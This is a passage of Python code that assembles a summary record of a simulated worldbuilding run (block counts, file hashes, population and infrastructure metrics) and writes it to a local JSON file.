    payload: Dict[str, object] = {
        "cycle": 5,
        "brick": BUILT_IN_BRICK,
        "active_blocks_living": res.active_blocks_living,
        "j_blocks_live": res.j_blocks_live,
        "k_blocks_live": res.k_blocks_live,
        "l_blocks_live": res.l_blocks_live,
        "m_blocks_live": res.m_blocks_live,
        "specialist_guilds_participating": res.specialist_guilds_active,
        "project_history_source": PROJECT_HISTORY_LI_FILENAME,
        "project_history_sha256": res.project_history_sha256,
        "upgraded_registry_sha256": res.upgraded_registry_sha256,
        "regions_covered": res.regions_covered,
        "frontier_polities_covered": res.frontier_polities_covered,
        "peer_federations": res.peer_federations,
        "epochs_stress_tested": res.epochs_simulated,
        "generations_completed": res.generations_completed,
        "emergent_worldbuilding_metrics": {
            "buildings_constructed": res.buildings_constructed,
            "infrastructure_networks_built": res.infrastructure_networks_built,
            "technologies_invented": res.technologies_invented,
            "population_start": res.population_start,
            "population_end": res.population_end,
            "population_growth_ratio": res.population_growth_ratio,
            "symbiotic_species_introduced": res.symbiotic_species_introduced,
            "min_structural_repairability": res.min_structural_repairability,
            "max_maintenance_debt": res.max_maintenance_debt,
        },
        "participating_councils": list(PARTICIPATING_COUNCILS),
        "cycle5_tip_sha256": res.cycle5_tip_sha256,
        "ratified_consensus_blocks": ratified_list,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path
